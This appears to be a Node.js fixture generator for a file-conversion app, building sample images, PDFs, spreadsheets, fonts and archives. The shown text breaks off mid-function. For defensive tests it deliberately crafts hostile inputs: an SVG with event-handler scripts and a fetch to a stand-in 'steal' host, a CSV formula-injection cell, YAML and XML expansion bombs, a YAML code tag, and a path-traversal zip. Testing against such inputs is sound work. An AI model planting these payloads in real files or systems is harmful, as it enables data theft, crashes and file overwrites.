#!/usr/bin/env node
/**
 * Deterministic test fixtures, generated from code. Third-party content is limited to
 * Geist Mono (SIL OFL 1.1, via Fontsource) for font tests and the files under static/
 * (see static/ATTRIBUTION.md); all of it is freely redistributable.
 * Output: packages/test-fixtures/generated/** plus manifest.json with the
 * known facts tests assert against.
 */
import { mkdir, writeFile } from 'node:fs/promises';
import { dirname, join } from 'node:path';
import { fileURLToPath } from 'node:url';
import sharp from 'sharp';
import gifenc from 'gifenc';
const { GIFEncoder, quantize, applyPalette } = gifenc;
import { PDFDocument, StandardFonts, rgb } from 'pdf-lib';
import QRCode from 'qrcode';
import * as XLSX from 'xlsx';
import { AlignmentType, Document, ExternalHyperlink, Footer, Header, HeadingLevel, ImageRun, LevelFormat, Packer, PageBreak, PageNumber, Paragraph, ShadingType, Table, TableCell, TableRow, TabStopType, TextRun, WidthType } from 'docx';
import { readFile, readdir } from 'node:fs/promises';
import { createRequire } from 'node:module';
import { gzipSync, zipSync, zlibSync } from 'fflate';
import opentype from 'opentype.js';
import wawoff2 from 'wawoff2';

const require = createRequire(import.meta.url);
const staticRoot = join(dirname(fileURLToPath(import.meta.url)), '..', 'static');

const root = join(dirname(fileURLToPath(import.meta.url)), '..', 'generated');
const manifest = {};

async function put(rel, bytes, facts = {}) {
  const path = join(root, rel);
  await mkdir(dirname(path), { recursive: true });
  await writeFile(path, bytes);
  manifest[rel] = { bytes: bytes.length, ...facts };
}

/** RGBA gradient with a fully transparent band and a semi-transparent band. */
function gradientRgba(w, h) {
  const px = Buffer.alloc(w * h * 4);
  for (let y = 0; y < h; y++) {
    for (let x = 0; x < w; x++) {
      const i = (y * w + x) * 4;
      px[i] = Math.round((x / (w - 1)) * 255);
      px[i + 1] = Math.round((y / (h - 1)) * 255);
      px[i + 2] = 160;
      px[i + 3] = x < w / 4 ? 0 : x < w / 2 ? 128 : 255;
    }
  }
  return px;
}

/** Two flat colour halves (left red, right blue) — used for orientation checks. */
function halves(w, h) {
  const px = Buffer.alloc(w * h * 3);
  for (let y = 0; y < h; y++)
    for (let x = 0; x < w; x++) {
      const i = (y * w + x) * 3;
      const left = x < w / 2;
      px[i] = left ? 220 : 20;
      px[i + 1] = 30;
      px[i + 2] = left ? 30 : 220;
    }
  return px;
}

function bmp24(w, h, rgb) {
  const row = Math.ceil((w * 3) / 4) * 4;
  const size = 54 + row * h;
  const b = Buffer.alloc(size);
  b.write('BM', 0, 'ascii');
  b.writeUInt32LE(size, 2);
  b.writeUInt32LE(54, 10);
  b.writeUInt32LE(40, 14);
  b.writeInt32LE(w, 18);
  b.writeInt32LE(h, 22);
  b.writeUInt16LE(1, 26);
  b.writeUInt16LE(24, 28);
  b.writeUInt32LE(row * h, 34);
  for (let y = 0; y < h; y++) {
    const dst = 54 + (h - 1 - y) * row; // bottom-up
    for (let x = 0; x < w; x++) {
      const s = (y * w + x) * 3;
      b[dst + x * 3] = rgb[s + 2];
      b[dst + x * 3 + 1] = rgb[s + 1];
      b[dst + x * 3 + 2] = rgb[s];
    }
  }
  return b;
}

async function images() {
  const W = 64;
  const H = 48;
  const rgba = gradientRgba(W, H);
  const raw = { raw: { width: W, height: H, channels: 4 } };
  await put('image/alpha-gradient.png', await sharp(rgba, raw).png().toBuffer(), { width: W, height: H, alpha: true });
  await put('image/alpha-gradient.webp', await sharp(rgba, raw).webp({ quality: 90 }).toBuffer(), { width: W, height: H, alpha: true });

  // Stored 80x40 with EXIF orientation 6 (rotate 90° CW) => displays as 40x80.
  const jpg = await sharp(halves(80, 40), { raw: { width: 80, height: 40, channels: 3 } })
    .jpeg({ quality: 92 })
    .withMetadata({ orientation: 6 })
    .toBuffer();
  await put('image/photo-orientation-6.jpg', jpg, { width: 40, height: 80, storedWidth: 80, storedHeight: 40, orientation: 6, exif: true });

  const opaque = await sharp(halves(64, 48), { raw: { width: 64, height: 48, channels: 3 } });
  await put('image/photo.avif', await opaque.clone().avif({ quality: 60, effort: 2 }).toBuffer(), { width: 64, height: 48 });
  await put('image/plain.tiff', await opaque.clone().tiff({ compression: 'lzw' }).toBuffer(), { width: 64, height: 48 });
  await put('image/plain.bmp', bmp24(32, 16, halves(32, 16)), { width: 32, height: 16 });

  // Animated GIF, 3 frames, 40x30.
  const gif = GIFEncoder();
  for (let f = 0; f < 3; f++) {
    const frame = new Uint8Array(40 * 30 * 4);
    for (let i = 0; i < 40 * 30; i++) {
      frame[i * 4] = f === 0 ? 255 : 0;
      frame[i * 4 + 1] = f === 1 ? 255 : 0;
      frame[i * 4 + 2] = f === 2 ? 255 : 0;
      frame[i * 4 + 3] = 255;
    }
    const palette = quantize(frame, 16);
    gif.writeFrame(applyPalette(frame, palette), 40, 30, { palette, delay: 200 });
  }
  gif.finish();
  await put('image/animated.gif', Buffer.from(gif.bytes()), { width: 40, height: 30, frames: 3 });

  // Hostile SVG: script, event handler, foreignObject, external image and CSS import.
  const svg = `<?xml version="1.0" encoding="UTF-8"?>
<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" width="200" height="100" viewBox="0 0 200 100" onload="alert(1)">
  <style>@import url("https://example.invalid/evil.css"); .bg { fill: #0b0d10; }</style>
  <script>fetch('https://example.invalid/steal')</script>
  <rect class="bg" width="200" height="100"/>
  <circle cx="50" cy="50" r="30" fill="#9bc7ff"/>
  <rect x="110" y="20" width="60" height="60" fill="#f2f4f7" onclick="alert(2)"/>
  <image href="https://example.invalid/tracker.png" x="0" y="0" width="10" height="10"/>
  <foreignObject width="100" height="100"><div xmlns="http://www.w3.org/1999/xhtml">html</div></foreignObject>
</svg>
`;
  await put('image/logo.svg', Buffer.from(svg), { width: 200, height: 100, hostile: ['script', 'onload', 'onclick', 'foreignObject', 'external image', '@import'] });

  const png = await sharp(rgba, raw).png().toBuffer();
  await put('image/corrupt.png', png.subarray(0, Math.floor(png.length / 2)), { corrupt: true });

  // A PNG header that claims 10000x10000 — must be refused before decoding.
  const huge = Buffer.from(png);
  huge.writeUInt32BE(10000, 16);
  huge.writeUInt32BE(10000, 20);
  await put('image/huge-header.png', huge, { claimedWidth: 10000, claimedHeight: 10000 });

  // A PNG named .jpg (extension mismatch).
  await put('image/actually-png.jpg', png, { realFormat: 'png' });

  // Flat-colour logo for vectorizing: three solid shapes on transparency, known colours.
  const logoSvg = `<svg xmlns="http://www.w3.org/2000/svg" width="240" height="160">
    <rect x="10" y="10" width="100" height="140" fill="#e63946"/>
    <circle cx="170" cy="60" r="50" fill="#1d3557"/>
    <polygon points="130,150 230,150 180,110" fill="#2a9d8f"/>
  </svg>`;
  await put('image/logo-flat.png', await sharp(Buffer.from(logoSvg)).png().toBuffer(), { width: 240, height: 160, colors: ['#e63946', '#1d3557', '#2a9d8f'] });

  // Multi-size icon (16, 32, 48) with PNG-encoded entries, as modern favicons are.
  const sizes = [16, 32, 48];
  const pngs = await Promise.all(sizes.map((s) => sharp(Buffer.from(logoSvg)).resize(s, s, { fit: 'contain', background: { r: 0, g: 0, b: 0, alpha: 0 } }).png().toBuffer()));
  const header = Buffer.alloc(6 + 16 * sizes.length);
  header.writeUInt16LE(0, 0);
  header.writeUInt16LE(1, 2);
  header.writeUInt16LE(sizes.length, 4);
  let offset = header.length;
  sizes.forEach((s, i) => {
    const o = 6 + i * 16;
    header[o] = s;
    header[o + 1] = s;
    header.writeUInt16LE(1, o + 4);
    header.writeUInt16LE(32, o + 6);
    header.writeUInt32LE(pngs[i].length, o + 8);
    header.writeUInt32LE(offset, o + 12);
    offset += pngs[i].length;
  });
  await put('image/favicon.ico', Buffer.concat([header, ...pngs]), { sizes, largest: 48 });
}

async function pdfs() {
  const make = async (label, count, sizes) => {
    const doc = await PDFDocument.create();
    doc.setProducer('FileLynx fixtures');
    doc.setCreationDate(new Date('2026-01-01T00:00:00Z'));
    doc.setModificationDate(new Date('2026-01-01T00:00:00Z'));
    const font = await doc.embedFont(StandardFonts.Helvetica);
    for (let i = 1; i <= count; i++) {
      const page = doc.addPage(sizes?.[i - 1] ?? [595.28, 841.89]);
      page.drawText(`${label} page ${i}`, { x: 72, y: page.getHeight() - 100, size: 24, font, color: rgb(0.05, 0.05, 0.08) });
      page.drawText(`FileLynx fixture — Unicode-free body text for extraction, line ${i}.`, { x: 72, y: page.getHeight() - 140, size: 12, font });
    }
    return doc.save({ useObjectStreams: false });
  };
  await put('pdf/three-pages.pdf', await make('Alpha', 3, [[595.28, 841.89], [841.89, 595.28], [612, 792]]), {
    pages: 3,
    text: ['Alpha page 1', 'Alpha page 2', 'Alpha page 3'],
  });
  await put('pdf/two-pages.pdf', await make('Beta', 2), { pages: 2, text: ['Beta page 1', 'Beta page 2'] });

  // A "brochure": one A4 page with a large, high-quality photo and real text. Compress PDF
  // must shrink the photo and leave the text extractable.
  {
    const w = 2400;
    const h = 1600;
    const px = Buffer.alloc(w * h * 3);
    for (let y = 0; y < h; y++)
      for (let x = 0; x < w; x++) {
        const i = (y * w + x) * 3;
        const n = ((x * 7919 + y * 104729) % 97) - 48; // deterministic grain, like a photo sensor
        px[i] = Math.max(0, Math.min(255, 60 + (x / w) * 150 + n));
        px[i + 1] = Math.max(0, Math.min(255, 90 + (y / h) * 120 + n));
        px[i + 2] = Math.max(0, Math.min(255, 170 - (x / w) * 80 + n));
      }
    const jpeg = await sharp(px, { raw: { width: w, height: h, channels: 3 } }).jpeg({ quality: 95, chromaSubsampling: '4:4:4' }).toBuffer();
    const doc = await PDFDocument.create();
    doc.setProducer('FileLynx fixtures');
    doc.setCreationDate(new Date('2026-01-01T00:00:00Z'));
    doc.setModificationDate(new Date('2026-01-01T00:00:00Z'));
    const font = await doc.embedFont(StandardFonts.Helvetica);
    const page = doc.addPage([595.28, 841.89]);
    const img = await doc.embedJpg(jpeg);
    page.drawImage(img, { x: 48, y: 400, width: 499, height: 333 });
    page.drawText('Photo brochure', { x: 48, y: 780, size: 24, font });
    page.drawText('This text must survive compression.', { x: 48, y: 360, size: 12, font });
    await put('pdf/photo.pdf', await doc.save({ useObjectStreams: false }), { pages: 1, text: ['Photo brochure', 'This text must survive compression.'], imagePixels: [w, h] });
  }

  // "Scanned" PDF: a single image-only page, no text layer.
  const scan = await PDFDocument.create();
  const noise = Buffer.alloc(200 * 120 * 3);
  for (let i = 0; i < noise.length; i++) noise[i] = (i * 7919) % 251;
  const img = await scan.embedPng(await sharp(noise, { raw: { width: 200, height: 120, channels: 3 } }).png().toBuffer());
  scan.addPage([400, 240]).drawImage(img, { x: 0, y: 0, width: 400, height: 240 });
  await put('pdf/scanned.pdf', await scan.save({ useObjectStreams: false }), { pages: 1, text: [] });

  // Encrypted marker: a trailer that references an /Encrypt dictionary.
  const plain = Buffer.from(await make('Secret', 1)).toString('latin1');
  const encrypted = plain.replace(/trailer\s*<<\s*/, (m) => `${m}/Encrypt << /Filter /Standard /V 1 /R 2 /P -4 /O <00> /U <00> >>\n`);
  if (encrypted === plain) throw new Error('could not inject /Encrypt');
  await put('pdf/encrypted.pdf', Buffer.from(encrypted, 'latin1'), { encrypted: true });

  await put('pdf/not-a-pdf.pdf', Buffer.from('%PDF-1.7\nthis is not really a pdf\n'), { corrupt: true });
}

async function qr() {
  const url = 'https://filelynx.app/qr-fixture?source=test';
  const png = await QRCode.toBuffer(url, { errorCorrectionLevel: 'M', margin: 4, scale: 8 });
  await put('qr/url.png', png, { text: url });
  // The same code inside a larger, noisy "photo".
  const bg = Buffer.alloc(900 * 700 * 3);
  for (let i = 0; i < bg.length; i++) bg[i] = 150 + ((i * 31) % 70);
  const photo = await sharp(bg, { raw: { width: 900, height: 700, channels: 3 } })
    .composite([{ input: png, left: 310, top: 180 }])
    .jpeg({ quality: 85 })
    .toBuffer();
  await put('qr/in-photo.jpg', photo, { text: url });
  await put('qr/no-code.png', await sharp(bg, { raw: { width: 900, height: 700, channels: 3 } }).png().toBuffer(), { text: null });
}

async function data() {
  const csv =
    'id,name,city,notes,amount\r\n' +
    '1,Äiti Mäkinen,Helsinki,"Says ""hei"", then leaves",12.50\r\n' +
    '2,山田 太郎,東京,"Line one\nLine two",-3\r\n' +
    '3,Zoë 🦊,"Paris, FR",=HYPERLINK("http://example.invalid"),+44\r\n' +
    '4,Empty,,,0\r\n';
  await put('data/sample.csv', Buffer.from('﻿' + csv, 'utf8'), {
    rows: 4,
    columns: ['id', 'name', 'city', 'notes', 'amount'],
    formulaCells: 1,
    bom: true,
  });
  await put('data/sample.tsv', Buffer.from('id\tname\tscore\n1\tÅsa\t9.5\n2\tBjörn\t7\n'), { rows: 2, columns: ['id', 'name', 'score'] });
  const json = [
    { id: 1, name: 'Ada', tags: ['math', 'engines'], address: { city: 'London', zip: 'NW1' }, active: true },
    { id: 2, name: 'Grace', tags: [], address: { city: 'Arlington' }, active: false, note: '@risk' },
    // eslint-disable-next-line no-loss-of-precision -- deliberately beyond 2^53 to exercise precision warnings
    { id: 3, name: 'Émilie 🦊', address: null, big: 12345678901234567890 },
  ];
  await put('data/sample.json', Buffer.from(JSON.stringify(json, null, 2).replace('1.2345678901234567e+19', '12345678901234567890')), {
    rows: 3,
    flatColumns: ['id', 'name', 'tags', 'address.city', 'address.zip', 'active', 'note', 'big'],
  });
  const yaml = `# Service configuration
defaults: &defaults
  retries: 3
  timeout: 30
service:
  <<: *defaults
  name: "filelynx"
  ports: [80, 443]
  enabled: true
`;
  await put('data/sample.yaml', Buffer.from(yaml), { keys: ['defaults', 'service'] });
  let bomb = 'a: &a ["lol","lol","lol","lol","lol","lol","lol","lol","lol"]\n';
  const letters = 'bcdefghij';
  for (let i = 0; i < letters.length; i++) {
    const prev = i === 0 ? 'a' : letters[i - 1];
    bomb += `${letters[i]}: &${letters[i]} [${Array(9).fill(`*${prev}`).join(',')}]\n`;
  }
  await put('data/bomb.yaml', Buffer.from(bomb), { malicious: 'alias expansion' });
  await put('data/custom-tag.yaml', Buffer.from('value: !!js/function "function () { return 1 }"\n'), { malicious: 'custom tag' });
  const config = { name: 'filelynx', version: 2, debug: false, server: { host: '0.0.0.0', ports: [80, 443] }, owners: [{ name: 'Ada' }, { name: 'Grace' }] };
  await put('data/config.json', Buffer.from(JSON.stringify(config, null, 2) + '\n'), { keys: Object.keys(config) });
  await put('data/malformed.json', Buffer.from('{"a": 1, "b": [1, 2,}\n'), { corrupt: true });
}

async function office() {
  // Spreadsheet with two sheets, Unicode, numbers, a date, a formula and an empty cell.
  // Dates are local midnight: SheetJS converts Date objects to day serials in local time.
  const people = [
    ['id', 'name', 'city', 'joined', 'score'],
    [1, 'Äiti Mäkinen', 'Helsinki', new Date(2024, 0, 15), 12.5],
    [2, '山田 太郎', '東京', new Date(2023, 6, 1), -3],
    [3, 'Zoë 🦊', 'Paris, FR', new Date(2022, 11, 31), 44],
    [4, 'Empty', '', null, 0],
  ];
  const wb = XLSX.utils.book_new();
  const ws = XLSX.utils.aoa_to_sheet(people, { cellDates: true });
  ws['F1'] = { t: 's', v: 'double' };
  for (let r = 2; r <= 5; r++) ws[`F${r}`] = { t: 'n', f: `E${r}*2`, v: (people[r - 1][4] ?? 0) * 2 };
  ws['!ref'] = 'A1:F5';
  XLSX.utils.book_append_sheet(wb, ws, 'People');
  XLSX.utils.book_append_sheet(wb, XLSX.utils.aoa_to_sheet([['metric', 'value'], ['total', 53.5], ['rows', 4]]), 'Totals');
  const facts = { sheets: ['People', 'Totals'], rows: 4, columns: ['id', 'name', 'city', 'joined', 'score', 'double'] };
  await put('office/sample.xlsx', XLSX.write(wb, { type: 'buffer', bookType: 'xlsx', compression: true }), facts);
  await put('office/sample.ods', XLSX.write(wb, { type: 'buffer', bookType: 'ods' }), facts);
  await put('office/sample.xls', XLSX.write(wb, { type: 'buffer', bookType: 'biff8' }), facts);

  // Word document with headings, inline formatting, a list, a table and a link.
  const doc = new Document({
    numbering: { config: [{ reference: 'bullets', levels: [{ level: 0, format: 'bullet', text: '•', alignment: 'left' }] }] },
    sections: [
      {
        children: [
          new Paragraph({ text: 'Quarterly report', heading: HeadingLevel.HEADING_1 }),
          new Paragraph({ children: [new TextRun('Revenue grew '), new TextRun({ text: '12%', bold: true }), new TextRun(' while costs stayed '), new TextRun({ text: 'flat', italics: true }), new TextRun('.')] }),
          new Paragraph({ text: 'Highlights', heading: HeadingLevel.HEADING_2 }),
          new Paragraph({ text: 'New office in Tampere', numbering: { reference: 'bullets', level: 0 } }),
          new Paragraph({ text: 'Hiring: 3 engineers — Ünïcödé ✓', numbering: { reference: 'bullets', level: 0 } }),
          new Table({
            rows: [
              new TableRow({ children: [new TableCell({ children: [new Paragraph('Quarter')] }), new TableCell({ children: [new Paragraph('Revenue')] })] }),
              new TableRow({ children: [new TableCell({ children: [new Paragraph('Q1')] }), new TableCell({ children: [new Paragraph('100')] })] }),
              new TableRow({ children: [new TableCell({ children: [new Paragraph('Q2')] }), new TableCell({ children: [new Paragraph('112')] })] }),
            ],
          }),
          new Paragraph({ children: [new TextRun('Details at '), new ExternalHyperlink({ link: 'https://example.com/report', children: [new TextRun({ text: 'example.com', style: 'Hyperlink' })] }), new TextRun('.')] }),
        ],
      },
    ],
  });
  await put('office/sample.docx', await Packer.toBuffer(doc), { headings: ['Quarterly report', 'Highlights'], tableRows: 3, bold: '12%', link: 'https://example.com/report' });

  // A longer report for Word → PDF: header and footer with page numbers, Calibri body,
  // justified text across pages, numbered and nested lists, a table with a repeated header
  // row, shading and a merged cell, a picture, a dot-leader tab, a page break, Cyrillic.
  const logo = await sharp({ create: { width: 160, height: 80, channels: 3, background: { r: 40, g: 110, b: 200 } } }).png().toBuffer();
  const lorem =
    'FileLynx lays out this paragraph on the device, line by line, using the same letter widths as the Office font it replaces. The text is long enough to wrap several times, so justification, line spacing and page breaks are all exercised by the test.';
  const cell = (text, opts = {}) => new TableCell({ children: [new Paragraph({ children: [new TextRun({ text, bold: !!opts.bold })] })], ...opts.cell });
  const report = new Document({
    title: 'Annual report',
    styles: { default: { document: { run: { font: 'Calibri', size: 22 }, paragraph: { spacing: { after: 160, line: 259 } } } } },
    numbering: {
      config: [
        {
          reference: 'steps',
          levels: [
            { level: 0, format: LevelFormat.DECIMAL, text: '%1.', alignment: AlignmentType.START, style: { paragraph: { indent: { left: 720, hanging: 360 } } } },
            { level: 1, format: LevelFormat.LOWER_LETTER, text: '%2)', alignment: AlignmentType.START, style: { paragraph: { indent: { left: 1440, hanging: 360 } } } },
          ],
        },
      ],
    },
    sections: [
      {
        headers: { default: new Header({ children: [new Paragraph({ alignment: AlignmentType.RIGHT, children: [new TextRun('Annual report 2026')] })] }) },
        footers: { default: new Footer({ children: [new Paragraph({ alignment: AlignmentType.CENTER, children: [new TextRun({ children: ['Page ', PageNumber.CURRENT, ' of ', PageNumber.TOTAL_PAGES] })] })] }) },
        children: [
          new Paragraph({ text: 'Annual report', heading: HeadingLevel.TITLE }),
          new Paragraph({ children: [new ImageRun({ type: 'png', data: logo, transformation: { width: 120, height: 60 } })] }),
          new Paragraph({ text: 'Summary', heading: HeadingLevel.HEADING_1 }),
          ...Array.from({ length: 6 }, (_, i) => new Paragraph({ alignment: AlignmentType.JUSTIFIED, children: [new TextRun(`${i + 1}. ${lorem}`)] })),
          new Paragraph({ text: 'Steps', heading: HeadingLevel.HEADING_1 }),
          new Paragraph({ text: 'Collect the numbers', numbering: { reference: 'steps', level: 0 } }),
          new Paragraph({ text: 'Check them twice', numbering: { reference: 'steps', level: 1 } }),
          new Paragraph({ text: 'Publish the report', numbering: { reference: 'steps', level: 0 } }),
          new Paragraph({ tabStops: [{ type: TabStopType.RIGHT, position: 9000, leader: 'dot' }], children: [new TextRun('Contents'), new TextRun('	7')] }),
          new Paragraph({ children: [new TextRun({ text: 'E = mc' }), new TextRun({ text: '2', superScript: true }), new TextRun({ text: ' and H' }), new TextRun({ text: '2', subScript: true }), new TextRun('O. Сводка за год.')] }),
          new Paragraph({ children: [new TextRun('Read more at '), new ExternalHyperlink({ link: 'https://filelynx.app/', children: [new TextRun({ text: 'filelynx.app', style: 'Hyperlink' })] }), new TextRun('.')] }),
          new Table({
            width: { size: 9000, type: WidthType.DXA },
            columnWidths: [3000, 3000, 3000],
            rows: [
              new TableRow({ tableHeader: true, children: [cell('Region', { bold: true, cell: { shading: { type: ShadingType.CLEAR, fill: 'D9E2F3', color: 'auto' } } }), cell('Quarter', { bold: true }), cell('Revenue', { bold: true })] }),
              new TableRow({ children: [cell('North', { cell: { rowSpan: 2 } }), cell('Q1'), cell('100')] }),
              new TableRow({ children: [cell('Q2'), cell('112')] }),
              ...Array.from({ length: 30 }, (_, i) => new TableRow({ children: [cell(`Region ${i + 2}`), cell(`Q${(i % 4) + 1}`), cell(String(90 + i))] })),
            ],
          }),
          new Paragraph({ children: [new PageBreak()] }),
          new Paragraph({ text: 'Appendix', heading: HeadingLevel.HEADING_1 }),
          new Paragraph('The last page.'),
        ],
      },
    ],
  });
  await put('office/report.docx', await Packer.toBuffer(report), { pagesAtLeast: 3, texts: ['Annual report', 'Page 1 of', 'Сводка', 'Appendix', 'Region 31'] });
}

async function text() {
  const md = `# Release notes

FileLynx **2.0** adds *Office* support.

## Changes

- Spreadsheets: XLSX, ODS and XLS
- Documents: DOCX to HTML and Markdown

| Format | Read | Write |
| --- | --- | --- |
| XLSX | yes | yes |

\`\`\`js
console.log("hi");
\`\`\`

See [the docs](https://example.com/docs).
`;
  await put('text/sample.md', Buffer.from(md), { headings: ['Release notes', 'Changes'], link: 'https://example.com/docs' });
  const html = `<!doctype html>
<html lang="en"><head><meta charset="utf-8"><title>Release notes</title>
<style>body{font:16px sans-serif}</style><script>alert("x")</script></head>
<body><h1>Release notes</h1><p>FileLynx <strong>2.0</strong> adds <em>Office</em> support.</p>
<h2>Changes</h2><ul><li>Spreadsheets</li><li>Documents</li></ul>
<table><tr><th>Format</th><th>Read</th></tr><tr><td>XLSX</td><td>yes</td></tr></table>
<p>See <a href="https://example.com/docs">the docs</a>.</p></body></html>
`;
  await put('text/sample.html', Buffer.from(html), { headings: ['Release notes', 'Changes'], script: true });
  const xml = `<?xml version="1.0" encoding="UTF-8"?>
<catalog xmlns:x="urn:example">
  <!-- comment -->
  <book id="b1" lang="en"><title>Ada &amp; the Engine</title><price currency="EUR">12.50</price><tags><tag>math</tag><tag>history</tag></tags></book>
  <book id="b2" lang="fi"><title>Mäkinen 🦊</title><price currency="EUR">9</price><tags/></book>
</catalog>
`;
  await put('data/sample.xml', Buffer.from(xml), { root: 'catalog', books: 2 });
  const toml = `# Service configuration
title = "FileLynx"
enabled = true
released = 2026-01-15

[server]
host = "0.0.0.0"
ports = [80, 443]

[[users]]
name = "Ada"
admin = true

[[users]]
name = "Grace"
admin = false
`;
  await put('data/sample.toml', Buffer.from(toml), { keys: ['title', 'enabled', 'released', 'server', 'users'] });
  await put('data/billion-laughs.xml', Buffer.from('<?xml version="1.0"?><!DOCTYPE lolz [<!ENTITY lol "lol"><!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">]><lolz>&lol2;</lolz>\n'), { malicious: 'entity expansion' });
}

/** Minimal WOFF 1.0 writer, written independently of the engine's encoder (fixture input only). */
function woff1(sfnt) {
  const v = new DataView(sfnt.buffer, sfnt.byteOffset, sfnt.byteLength);
  const n = v.getUint16(4);
  const tables = [];
  for (let i = 0; i < n; i++) {
    const o = 12 + i * 16;
    const tag = String.fromCharCode(...sfnt.subarray(o, o + 4));
    const offset = v.getUint32(o + 8);
    const length = v.getUint32(o + 12);
    const data = sfnt.subarray(offset, offset + length);
    const z = zlibSync(data);
    tables.push({ tag, checksum: v.getUint32(o + 4), data, stored: z.length < data.length ? z : data });
  }
  tables.sort((a, b) => (a.tag < b.tag ? -1 : 1));
  const pad = (x) => (x + 3) & ~3;
  const head = 44 + 20 * n;
  const total = head + tables.reduce((s, t) => s + pad(t.stored.length), 0);
  const out = Buffer.alloc(total);
  out.write('wOFF', 0, 'latin1');
  out.writeUInt32BE(v.getUint32(0), 4);
  out.writeUInt32BE(total, 8);
  out.writeUInt16BE(n, 12);
  out.writeUInt32BE(12 + 16 * n + tables.reduce((s, t) => s + pad(t.data.length), 0), 16);
  let off = head;
  tables.forEach((t, i) => {
    const o = 44 + 20 * i;
    out.write(t.tag, o, 'latin1');
    out.writeUInt32BE(off, o + 4);
    out.writeUInt32BE(t.stored.length, o + 8);
    out.writeUInt32BE(t.data.length, o + 12);
    out.writeUInt32BE(t.checksum, o + 16);
    Buffer.from(t.stored).copy(out, off);
    off += pad(t.stored.length);
  });
  return out;
}

async function fonts() {
  // TrueType: Geist Mono (SIL OFL 1.1) as published by Fontsource, unpacked by Google's woff2.
  const dir = dirname(require.resolve('@fontsource/geist-mono/package.json'));
  const woff2Src = await readFile(join(dir, 'files', 'geist-mono-latin-400-normal.woff2'));
  const ttf = Buffer.from(await wawoff2.decompress(woff2Src));
  const ttfFacts = { family: 'Geist Mono', license: 'OFL-1.1', glyphs: opentype.parse(ttf.buffer.slice(ttf.byteOffset, ttf.byteOffset + ttf.byteLength)).numGlyphs };
  await put('font/sample.ttf', ttf, ttfFacts);
  await put('font/sample.woff2', Buffer.from(await wawoff2.compress(ttf)), ttfFacts);
  await put('font/sample.woff', await readFile(join(dir, 'files', 'geist-mono-latin-400-normal.woff')), ttfFacts);

  // CFF (PostScript outlines): a small font drawn here with opentype.js.
  const unitsPerEm = 1000;
  const notdef = new opentype.Glyph({ name: '.notdef', unicode: 0, advanceWidth: 600, path: new opentype.Path() });
  const glyphs = [notdef];
  'FLYNX'.split('').forEach((ch, i) => {
    const p = new opentype.Path();
    p.moveTo(80, 0);
    p.lineTo(80, 700);
    p.lineTo(220 + i * 40, 700);
    p.curveTo(500, 700, 520, 350, 300, 350);
    p.lineTo(220, 350);
    p.lineTo(220, 0);
    p.close();
    glyphs.push(new opentype.Glyph({ name: ch, unicode: ch.charCodeAt(0), advanceWidth: 600, path: p }));
  });
  const font = new opentype.Font({ familyName: 'FileLynx Fixture', styleName: 'Regular', unitsPerEm, ascender: 800, descender: -200, glyphs });
  const otf = Buffer.from(font.toArrayBuffer());
  const otfFacts = { family: 'FileLynx Fixture', glyphs: glyphs.length, flavor: 'OTTO' };
  await put('font/sample.otf', otf, otfFacts);
  await put('font/sample-cff.woff2', Buffer.from(await wawoff2.compress(otf)), otfFacts);
  await put('font/sample-cff.woff', woff1(new Uint8Array(otf)), otfFacts);
}

/** POSIX ustar writer for fixtures (independent of the engine's writer). */
function tar(files) {
  const blocks = [];
  for (const [name, data] of files) {
    const h = Buffer.alloc(512);
    h.write(name, 0, 'utf8');
    h.write('0000644\0', 100);
    h.write('0000000\0', 108);
    h.write('0000000\0', 116);
    h.write(data.length.toString(8).padStart(11, '0') + '\0', 124);
    h.write((1735689600).toString(8).padStart(11, '0') + '\0', 136); // 2025-01-01
    h.write('        ', 148);
    h[156] = 0x30;
    h.write('ustar\0', 257);
    h.write('00', 263);
    let sum = 0;
    for (const b of h) sum += b;
    h.write(sum.toString(8).padStart(6, '0') + '\0 ', 148);
    blocks.push(h, data, Buffer.alloc((512 - (data.length % 512)) % 512));
  }
  blocks.push(Buffer.alloc(1024));
  return Buffer.concat(blocks);
}

async function archives() {
  const files = [
    ['docs/readme.txt', Buffer.from('FileLynx archive fixture — Ünïcödé ✓\n')],
    ['docs/ünïcödé ✓.txt', Buffer.from('named with Unicode\n')],
    ['data/table.csv', Buffer.from('a,b\n1,2\n')],
    ['a/b/c/deep.txt', Buffer.from('x'.repeat(5000))],
  ];
  const facts = { files: files.map(([n]) => n) };
  await put('archive/sample.zip', Buffer.from(zipSync(Object.fromEntries(files.map(([n, d]) => [n, new Uint8Array(d)])))), facts);
  const t = tar(files);
  await put('archive/sample.tar', t, facts);
  await put('archive/sample.tar.gz', Buffer.from(gzipSync(t)), facts);
  // Hostile: path traversal and absolute paths must never be repacked as-is.
  await put('archive/traversal.zip', Buffer.from(zipSync({ '../escape.txt': new Uint8Array([1]), '/abs.txt': new Uint8Array([2]), 'ok.txt': new Uint8Array([3]) })), { unsafe: ['../escape.txt', '/abs.txt'] });
  // ZIP written the way old Windows tools do: CP437 name bytes, no UTF-8 flag. "résumé.txt" → r 0x82 sum 0x82 .txt
  {
    const name = Buffer.from([0x72, 0x82, 0x73, 0x75, 0x6d, 0x82, 0x2e, 0x74, 0x78, 0x74]);
    const data = Buffer.from('cp437\n');
    const crc = (await import('node:zlib')).crc32(data);
    const local = Buffer.alloc(30);
    local.writeUInt32LE(0x04034b50, 0); local.writeUInt16LE(10, 4); local.writeUInt16LE(0, 6); local.writeUInt16LE(0, 8);
    local.writeUInt32LE(crc, 14); local.writeUInt32LE(data.length, 18); local.writeUInt32LE(data.length, 22); local.writeUInt16LE(name.length, 26);
    const central = Buffer.alloc(46);
    central.writeUInt32LE(0x02014b50, 0); central.writeUInt16LE(20, 4); central.writeUInt16LE(10, 6); central.writeUInt16LE(0, 8); central.writeUInt16LE(0, 10);
    central.writeUInt32LE(crc, 16); central.writeUInt32LE(data.length, 20); central.writeUInt32LE(data.length, 24); central.writeUInt16LE(name.length, 28);
    central.writeUInt32LE(0, 42);
    const cdOffset = local.length + name.length + data.length;
    const eocd = Buffer.alloc(22);
    eocd.writeUInt32LE(0x06054b50, 0); eocd.writeUInt16LE(1, 8); eocd.writeUInt16LE(1, 10);
    eocd.writeUInt32LE(central.length + name.length, 12); eocd.writeUInt32LE(cdOffset, 16);
    await put('archive/cp437.zip', Buffer.concat([local, name, data, central, name, eocd]), { name: 'résumé.txt', encoding: 'cp437' });
  }
  // TAR with a pax header carrying a long Unicode path (> 100 bytes).
  {
    const long = 'projekte/' + 'ünïcödé-verzeichnis/'.repeat(5) + 'schluss ✓.txt';
    const record = (k, v) => {
      const body = ` ${k}=${v}\n`;
